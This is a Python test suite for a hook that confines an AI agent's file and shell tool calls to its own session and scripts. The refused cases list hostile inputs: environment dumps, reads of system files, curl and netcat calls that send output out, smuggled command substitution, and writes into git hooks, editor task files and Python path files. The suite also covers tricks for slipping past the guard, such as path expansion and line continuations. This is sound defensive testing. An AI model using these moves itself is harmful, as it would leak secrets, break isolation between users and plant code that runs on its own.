"""The wizard agent's tools reach only its session and the wizard's own scripts.

The agent runs with bypassPermissions; a PreToolUse hook decides every tool
call, so files outside the session and the wizard's assets, other tools and
other commands are refused with a reason the agent can act on.
"""

import asyncio
import json
import os

import pytest
from wizard_api.services import agent_tool_guard


@pytest.fixture()
def guard(tmp_path):
    wizard = tmp_path / "solution_wizard"
    (wizard / "scripts").mkdir(parents=True)
    for name in (
        "validate_blueprint.py",
        "scaffold_poc.py",
        "promote_template.py",
        "generate_schema.py",
        "run_wizard.py",
        "refresh_schema_model.py",
    ):
        (wizard / "scripts" / name).write_text("")
    (wizard / "SKILL.md").write_text("")
    session = tmp_path / "sessions" / "alice" / "s1"
    (session / "poc").mkdir(parents=True)
    other = tmp_path / "sessions" / "bob" / "s2"
    other.mkdir(parents=True)
    (other / "notes.json").write_text("{}")
    g = agent_tool_guard.ToolGuard(wizard, session)
    g.session, g.other = session, other
    return g


def test_the_attached_files_are_read_but_never_written(guard) -> None:
    # What the user attached, and the text read from it, stay as the user sent them:
    # a file the agent wrote there would sit in the composer as if the user had.
    files = guard.session / "attachments"
    (files / ".text").mkdir(parents=True)
    for target in (files / "spec.pdf", files / ".text" / "spec.docx.txt", files / "new.md"):
        assert guard.check("Read", {"file_path": str(target)}) is None
        for tool in ("Write", "Edit"):
            refused = guard.check(tool, {"file_path": str(target)})
            assert refused is not None and "attachments" in refused
    command = f"python scripts/run_wizard.py --output-dir {files}"
    assert guard.check("Bash", {"command": command}) is not None
    assert guard.check("Write", {"file_path": str(guard.session / "attachments.md")}) is None


def _blueprint(path, description="Asset id"):
    path.write_text(
        json.dumps(
            {
                "use_case": {"id": "uc", "name": "Tickets", "description": "d", "domain": "x"},
                "target_output_spec": {
                    "schema_name": "Ticket",
                    "fields": ["asset"],
                    "field_descriptions": {"asset": description},
                },
            }
        )
    )
    return path


def test_session_files_and_wizard_assets_are_allowed(guard) -> None:
    s = guard.session
    assert guard.check("Write", {"file_path": str(s / "use_case.blueprint.json")}) is None
    assert guard.check("Edit", {"file_path": str(s / "poc" / "run_poc.py")}) is None
    assert guard.check("Read", {"file_path": "SKILL.md"}) is None
    assert guard.check("Read", {"file_path": str(s / "poc" / "run_poc.py")}) is None
    assert guard.check("Glob", {"pattern": "references/*.md"}) is None
    assert guard.check("Grep", {"pattern": "Field", "path": str(s)}) is None
    assert guard.check("TodoWrite", {"todos": []}) is None


@pytest.mark.parametrize(
    "tool, tool_input",
    [
        ("Read", {"file_path": "/etc/hostname"}),
        ("Read", {"file_path": "/opt/other/file.txt"}),
        ("Read", {"file_path": "/var/run/other/file"}),
        ("Read", {"file_path": "../sessions/bob/s2/notes.json"}),
        ("Read", {"file_path": "~/notes.txt"}),
        ("Read", {"file_path": "~other/notes.txt"}),
        ("Read", {"file_path": "$HOME/notes.txt"}),
        ("Read", {"file_path": "${HOME}/notes.txt"}),
        ("Grep", {"pattern": "x", "path": "~/data"}),
        ("Glob", {"pattern": "~/*.txt"}),
        ("Glob", {"pattern": "*.txt", "path": "~/data"}),
        ("Glob", {"pattern": "{/opt,/srv}/*.txt"}),
        ("Write", {"file_path": "~/notes.txt"}),
        ("Edit", {"file_path": "~/notes.txt"}),
        ("Grep", {"pattern": "x", "path": "/etc"}),
        ("Glob", {"pattern": "/etc/*"}),
        ("Glob", {"pattern": "../**/*.json"}),
        ("Write", {"file_path": "SKILL.md"}),
        ("Write", {"file_path": "scripts/scaffold_poc.py"}),
        ("Edit", {"file_path": "/etc/passwd"}),
        ("WebFetch", {"url": "https://example.com"}),
        ("WebSearch", {"query": "x"}),
        ("Task", {"prompt": "x"}),
        ("NotebookEdit", {"notebook_path": "x.ipynb"}),
    ],
)
def test_files_outside_the_session_and_other_tools_are_refused(guard, tool, tool_input) -> None:
    assert guard.check(tool, tool_input)


def test_the_phase_files_are_read_but_never_written(guard) -> None:
    # SKILL.md sends the agent to phases/ for each phase's instructions.
    phase = "phases/1-requirements.md"
    assert guard.check("Read", {"file_path": phase}) is None
    assert guard.check("Glob", {"pattern": "phases/*.md"}) is None
    assert guard.check("Write", {"file_path": phase})
    assert guard.check("Edit", {"file_path": phase})


def test_a_path_the_tool_would_expand_is_refused_even_if_it_resolves_inside(guard) -> None:
    """``~/x`` joined to the working directory looks inside it; the tool opens it
    under the home directory, so the guard must not judge the unexpanded text."""
    inside = guard.cwd / "~" / "notes.txt"

    assert str(inside).startswith(str(guard.cwd))
    assert guard.check("Read", {"file_path": "~/notes.txt"})


def test_a_script_path_option_the_shell_would_expand_is_refused(guard) -> None:
    command = "python scripts/validate_blueprint.py --blueprint ~/use_case.blueprint.json"

    assert guard.check("Bash", {"command": command})


def test_the_schema_refresh_script_is_refused_even_on_the_sessions_schemas(guard) -> None:
    # SKILL.md Step 4.5 asks for it, but it imports the session's output_schema.py,
    # and the guard runs only scripts that run the wizard's own code.
    for target in (guard.session / "poc" / "schemas", guard.other):
        command = f"python scripts/refresh_schema_model.py --schemas-dir {target.as_posix()}"
        assert guard.check("Bash", {"command": command})


def test_a_session_path_with_a_tilde_later_in_it_is_still_readable(guard) -> None:
    assert guard.check("Read", {"file_path": str(guard.output / "draft~1.txt")}) is None


def test_another_users_session_cannot_be_read(guard) -> None:
    assert guard.check("Read", {"file_path": str(guard.other / "notes.json")})


@pytest.mark.parametrize(
    "command",
    [
        "env",
        "printenv",
        "cat /etc/hostname",
        "ls ..",
        "curl https://example.com",
        'python -c "import os; print(os.getcwd())"',
        "python scripts/validate_blueprint.py; env",
        "python scripts/validate_blueprint.py && curl x",
        "python scripts/validate_blueprint.py | nc host 80",
        "python scripts/validate_blueprint.py > /tmp/x",
        "python scripts/validate_blueprint.py --blueprint $HOME/x",
        "python scripts/promote_template.py --pattern x",
        "python ../solution_wizard/scripts/../../other.py",
        "python poc/run_poc.py",
        "bash -c 'python scripts/validate_blueprint.py'",
        "python scripts/validate_blueprint.py --blueprint /etc/hostname",
        "python -c 'import ast; ast.parse(open('$(date)').read())'",
        "python -c \"import ast; ast.parse(open('$(date)').read())\"",
        "python -c \"import ast; ast.parse(open('`date`').read())\"",
        'python -c "import gaik" ; env',
        "python scripts/validate_blueprint.py --output SKILL.md",
        "python scripts/validate_blueprint.py --output ./references/x.md",
        "python scripts/generate_schema.py --requirements r.md --output-dir templates",
        "python scripts/run_wizard.py --export-schema",
        "python scripts/scaffold_poc.py --blue /etc/hostname",
        "python scripts/validate_blueprint.py extra",
        "python scripts/generate_schema.py --base-url https://example.com/v1",
        "python scripts/generate_schema.py --base-url env:OPENAI_BASE_URL",
    ],
)
def test_bash_runs_nothing_but_the_wizards_scripts(guard, command) -> None:
    assert guard.check("Bash", {"command": command})


def test_the_skills_own_commands_are_allowed(guard) -> None:
    bp = _blueprint(guard.session / "use_case.blueprint.json")
    for command in (
        f"python scripts/validate_blueprint.py --blueprint {bp}",
        f"python3 scripts/scaffold_poc.py --blueprint {bp} --synthetic",
        f"python -c \"import ast; ast.parse(open('{guard.session}/poc/run_poc.py').read())\"",
        'python -c "import gaik.software_modules.report_writer"',
    ):
        assert guard.check("Bash", {"command": command}) is None, command


def test_the_ai_act_screening_scripts_are_allowed(guard) -> None:
    """SKILL.md Phase 12 has the agent check and render the screening it wrote."""
    s = guard.session
    check = "python ai_act_screening/scripts/check_screening.py"
    render = "python3 ai_act_screening/scripts/render_brief.py"
    for command in (
        f"{check} --pack {s}",
        f"{check} --pack {s} --status",
        f"{check} --pack {s} --hash",
        f"{check} --pack {s} --transcript {s}/conversation.md",
        f"{check} --pack {s} --screening {s}/ai_act_screening.json",
        f"{render} --pack {s}",
        f"{render} --pack {s} --outdated",
    ):
        assert guard.check("Bash", {"command": command}) is None, command


@pytest.mark.parametrize(
    "command",
    [
        # a path outside the session
        "python ai_act_screening/scripts/check_screening.py --pack {other}",
        "python ai_act_screening/scripts/check_screening.py --pack {session} --transcript /etc/x",
        "python ai_act_screening/scripts/render_brief.py --pack /etc",
        # an option the script does not have, an abbreviation, a value on a flag
        "python ai_act_screening/scripts/render_brief.py --pack {session} --output {session}/x.md",
        "python ai_act_screening/scripts/check_screening.py --pack {session} --stat",
        "python ai_act_screening/scripts/check_screening.py --pack {session} --status=yes",
        # nothing may be chained on
        "python ai_act_screening/scripts/check_screening.py --pack {session} --status; env",
        "python ai_act_screening/scripts/render_brief.py --pack {session} > /tmp/x",
    ],
)
def test_the_screening_scripts_keep_to_the_session_and_their_own_options(guard, command) -> None:
    command = command.format(session=guard.session, other=guard.other)

    assert guard.check("Bash", {"command": command})


@pytest.mark.parametrize(
    "command",
    [
        # a screening script's name, from the folder of the wizard's own scripts
        "python scripts/check_screening.py --pack {session}",
        "python scripts/render_brief.py --pack {session}",
        # the screening folder is not another place for the wizard's scripts
        "python ai_act_screening/scripts/validate_blueprint.py --blueprint {session}/b.json",
        # a file of that name in the session, or beside the references
        "python {session}/render_brief.py --pack {session}",
        "python ai_act_screening/references/render_brief.py --pack {session}",
        "python ai_act_screening/scripts/../../scripts/render_brief.py --pack {session}",
    ],
)
def test_a_script_is_run_only_from_its_own_folder(guard, command) -> None:
    command = command.format(session=guard.session)

    assert guard.check("Bash", {"command": command})


def test_the_screening_scripts_are_not_metered(guard) -> None:
    """They call no model and no network, so they fall under no metered limit."""
    command = f"python ai_act_screening/scripts/render_brief.py --pack {guard.session}"

    assert agent_tool_guard.call_kind("Bash", {"command": command}) == (
        "command",
        "render_brief.py",
    )


def test_model_ids_endpoints_and_continued_lines_are_allowed(guard, monkeypatch) -> None:
    monkeypatch.setenv("AITTA_BASE_URL", "https://aitta-api.csc.fi/openai/v1")
    s = guard.session
    command = (
        f"python scripts/generate_schema.py \\\n"
        f"    --requirements {s}/poc/prompts/extraction_requirements.md \\\n"
        f"    --schema-name Ticket \\\n"
        f"    --output-dir {s}/poc \\\n"
        f"    --provider litellm --model azure/gpt-6-luna \\\n"
        f"    --base-url https://aitta-api.csc.fi/openai/v1"
    )
    assert guard.check("Bash", {"command": command}) is None
    assert guard.check("Bash", {"command": "python scripts/run_wizard.py --show-registry"}) is None


def test_scaffolding_follows_the_blueprints_output_dir(guard) -> None:
    bp = guard.session / "use_case.blueprint.json"
    data = json.loads(_blueprint(bp).read_text())
    data["package"] = {"output_dir": "/srv/elsewhere"}
    bp.write_text(json.dumps(data))

    assert guard.check("Bash", {"command": f"python scripts/scaffold_poc.py --blueprint {bp}"})
    ok = f"python scripts/scaffold_poc.py --blueprint {bp} --output-dir {guard.session}"
    assert guard.check("Bash", {"command": ok}) is None


def test_scaffolding_among_the_users_attachments_is_refused(guard) -> None:
    bp = guard.session / "use_case.blueprint.json"
    data = json.loads(_blueprint(bp).read_text())
    data["package"] = {"output_dir": str(guard.session / "attachments")}
    bp.write_text(json.dumps(data))

    assert guard.check("Bash", {"command": f"python scripts/scaffold_poc.py --blueprint {bp}"})


def test_a_call_the_guard_cannot_decide_is_refused(guard, monkeypatch) -> None:
    def broken(*_args):
        raise TypeError("unexpected input")

    monkeypatch.setattr(guard, "check", broken)
    denied = asyncio.run(guard.hook({"tool_name": "Read", "tool_input": {}}, None, None))

    assert denied["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_scaffolding_a_blueprint_with_unprepared_text_is_refused(guard) -> None:
    bp = _blueprint(guard.session / "use_case.blueprint.json", 'Asset "id" with quotes')

    reason = guard.check("Bash", {"command": f"python scripts/scaffold_poc.py --blueprint {bp}"})

    assert reason and "double quotes" in reason


def test_the_hook_answers_in_the_sdk_format(guard) -> None:
    denied = asyncio.run(
        guard.hook({"tool_name": "Bash", "tool_input": {"command": "env"}}, None, None)
    )
    allowed = asyncio.run(
        guard.hook({"tool_name": "Read", "tool_input": {"file_path": "SKILL.md"}}, None, None)
    )

    assert denied["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert denied["hookSpecificOutput"]["permissionDecisionReason"]
    assert allowed == {}


def test_the_agent_is_started_with_the_hook(tmp_path) -> None:
    from wizard_api.services import agent_service

    if not agent_service._SDK_AVAILABLE:
        pytest.skip("claude_agent_sdk is not installed")
    guard = agent_tool_guard.ToolGuard(tmp_path, tmp_path / "out")
    options = agent_service._build_options(tmp_path, tmp_path / "out", guard=guard)

    [matcher] = options.hooks["PreToolUse"]
    assert matcher.matcher is None  # every tool, not only Bash
    assert matcher.hooks[0].__self__.__class__ is agent_tool_guard.ToolGuard


def test_an_endpoint_the_deployment_does_not_configure_is_refused(guard, monkeypatch) -> None:
    """A provider's domain is not enough: the call would carry the deployment's key."""
    monkeypatch.setenv("AZURE_ENDPOINT", "https://ours.openai.azure.com/")
    base = "python scripts/generate_schema.py --provider azure --base-url "

    assert guard.check("Bash", {"command": base + "https://ours.openai.azure.com/v1"}) is None
    assert guard.check("Bash", {"command": base + "https://theirs.openai.azure.com/v1"})
    assert guard.check("Bash", {"command": base + "env:AZURE_ENDPOINT"})


@pytest.mark.parametrize(
    "continued",
    [
        # inside double quotes bash drops the backslash-newline and glues the parts
        '--blueprint "{a}/x\\\n{b}/use_case.blueprint.json"',
        # inside single quotes bash keeps both characters
        "--blueprint '{a}/use_case.blueprint.json\\\n'",
        # inside a word bash glues the parts
        "--blueprint {a}/..\\\n/{b}/use_case.blueprint.json",
        # backslash-CR is an escaped CR to bash, and the LF after it ends the command
        "--blueprint \\\r\n{a}/use_case.blueprint.json",
    ],
)
def test_a_continued_line_is_read_only_where_it_separates_words(guard, continued) -> None:
    """Joined any other way, the guard would check another path than bash opens."""
    command = "python scripts/validate_blueprint.py " + continued.format(
        a=guard.session, b=guard.other
    )
    assert guard.check("Bash", {"command": command})
    assert agent_tool_guard.call_kind("Bash", {"command": command})[1] is None


@pytest.mark.parametrize(
    "where",
    [
        ".git/hooks/pre-commit",
        "poc/.git/config",
        "poc/.vscode/tasks.json",
        "poc/.claude/settings.json",
        "poc/.venv/bin/activate",
        "poc/node_modules/pkg/index.js",
        "poc/lib/Site-Packages/x.pth",
        "poc/dist-packages/x.pth",
        "poc/.git",
        "poc/.GIT",
        "poc/HEAD",
    ],
)
@pytest.mark.parametrize("tool", ["Write", "Edit"])
def test_nothing_is_written_where_programs_load_settings_hooks_or_code(guard, tool, where):
    """Hidden and package folders and a .git file: the wizard writes none of them."""
    reason = guard.check(tool, {"file_path": str(guard.session / where)})

    assert reason and "Nothing is written in" in reason


@pytest.mark.parametrize(
    "where",
    [
        "poc/a\\b.txt",
        "poc/data./rows.csv",
        "poc/data /rows.csv",
        "poc/ data/rows.csv",
        "poc/\u00a0data/rows.csv",
        "poc/data\u200b/rows.csv",
        "poc/docume~1/rows.csv",
        "poc/x.",
    ],
)
@pytest.mark.parametrize("tool", ["Write", "Edit"])
def test_a_name_that_is_another_path_on_windows_is_not_written(guard, tool, where):
    """Packages are opened on Windows too, so a name must be the same there."""
    reason = guard.check(tool, {"file_path": str(guard.session / where)})

    assert reason and "Nothing is written in" in reason


def test_the_resolved_path_is_judged(guard) -> None:
    """The file that would be opened, whichever way the path to it is written."""
    hidden = guard.session / ".git"
    hidden.mkdir()
    (guard.session / "docs").mkdir(exist_ok=True)
    (guard.session / "docs" / "link").symlink_to(hidden, target_is_directory=True)
    for path in (
        f"{guard.session}/poc/../.git/x",
        os.path.relpath(hidden / "x", guard.cwd),
        str(guard.session / "docs" / "link" / "x"),
    ):
        reason = guard.check("Write", {"file_path": path})
        assert reason and "Nothing is written in .git" in reason, path


def test_nothing_is_written_in_a_python_environment(guard) -> None:
    """Made without a dot, it loads code from its own folders all the same."""
    venv = guard.session / "poc" / "venv"
    venv.mkdir()
    (venv / "pyvenv.cfg").write_text("home = /usr/bin\n")
    conda = guard.session / "poc" / "env"
    (conda / "conda-meta").mkdir(parents=True)

    for path in (venv / "bin" / "activate", conda / "lib" / "x.pth"):
        reason = guard.check("Write", {"file_path": str(path)})
        assert reason and "Nothing is written in" in reason, path


@pytest.mark.parametrize("where", ["docs/pyvenv.cfg", "PyVenv.CFG", "docs/conda-meta/history"])
def test_no_folder_is_made_a_python_environment(guard, where) -> None:
    """A script writes in fixed folders below the one it is given (docs/ under
    generate_docs.py's --output-dir): none of them may become an environment."""
    reason = guard.check("Write", {"file_path": str(guard.session / where)})

    assert reason and "Nothing is written in" in reason


@pytest.mark.parametrize(
    "where",
    [
        "poc/.env.example",
        "poc/.gitignore",
        "poc/run_poc.py",
        "poc/my data/rows~1.csv",
        "use_case.blueprint.json",
    ],
)
def test_hidden_files_and_ordinary_folders_are_written(guard, where) -> None:
    assert guard.check("Write", {"file_path": str(guard.session / where)}) is None


def test_a_hidden_folder_above_the_session_does_not_count(tmp_path) -> None:
    """Only what is below the session directory is judged: its place is the server's."""
    session = tmp_path / ".sessions" / "alice" / "s1"
    session.mkdir(parents=True)
    g = agent_tool_guard.ToolGuard(tmp_path / "wizard", session)

    assert g.check("Write", {"file_path": str(session / "poc" / "run_poc.py")}) is None


@pytest.mark.parametrize(
    "command",
    [
        "python scripts/scaffold_poc.py --blueprint {s}/use_case.blueprint.json "
        "--output-dir {s}/.vscode",
        "python scripts/generate_schema.py --requirements {s}/r.md --output-dir {s}/node_modules",
        "python scripts/generate_docs.py --blueprint {s}/use_case.blueprint.json "
        "--output-dir {s}/poc/.claude",
        "python scripts/validate_blueprint.py --blueprint {s}/.git/use_case.blueprint.json",
    ],
)
def test_a_script_path_in_such_a_folder_is_refused(guard, command) -> None:
    (guard.cwd / "scripts" / "generate_docs.py").write_text("")
    _blueprint(guard.session / "use_case.blueprint.json")

    reason = guard.check("Bash", {"command": command.format(s=guard.session)})

    assert reason and "Nothing is written in" in reason


def test_a_script_writes_into_no_python_environment(guard) -> None:
    venv = guard.session / "venv"
    venv.mkdir()
    (venv / "pyvenv.cfg").write_text("home = /usr/bin\n")
    command = f"python scripts/generate_schema.py --requirements {guard.session}/r.md --output-dir "

    assert "Nothing is written in venv" in guard.check("Bash", {"command": command + str(venv)})
    assert guard.check("Bash", {"command": command + str(guard.session / "poc")}) is None


def test_a_hidden_file_a_script_reads_is_judged_as_a_file(guard) -> None:
    bp = _blueprint(guard.session / ".blueprint.json")

    assert (
        guard.check("Bash", {"command": f"python scripts/validate_blueprint.py --blueprint {bp}"})
        is None
    )


def test_scaffolding_into_a_hidden_folder_the_blueprint_names_is_refused(guard) -> None:
    bp = guard.session / "use_case.blueprint.json"
    data = json.loads(_blueprint(bp).read_text())
    data["package"] = {"output_dir": str(guard.session / ".vscode")}
    bp.write_text(json.dumps(data))

    reason = guard.check("Bash", {"command": f"python scripts/scaffold_poc.py --blueprint {bp}"})

    assert reason and "Nothing is written in .vscode" in reason


@pytest.mark.parametrize("script", ["scripts/generate_schema.py", "scripts/scaffold_poc.py"])
def test_a_script_may_list_its_options(guard, script) -> None:
    """argparse prints them and exits, so not even generate_schema.py calls a model."""
    command = f"python {script} --help"

    decision = guard.decide("Bash", {"command": command})

    assert decision.code == "ok" and decision.reason is None
    assert decision.kind == "command"
    assert guard.turn_calls == 0


@pytest.mark.parametrize(
    "command",
    [
        "python scripts/generate_schema.py --help --output-dir {s}",
        "python scripts/generate_schema.py --output-dir {s} --help",
        "python scripts/generate_schema.py --help --help",
        "python scripts/generate_schema.py --help=x",
        "python scripts/promote_template.py --help",
        "python {s}/generate_schema.py --help",
    ],
)
def test_help_is_allowed_only_alone_and_for_a_wizard_script(guard, command) -> None:
    command = command.format(s=guard.session)

    assert guard.check("Bash", {"command": command})
    if "--output-dir" in command:
        # Refused, it uses up nothing; it would have been a model call.
        assert agent_tool_guard.call_kind("Bash", {"command": command})[0] == "model_script"
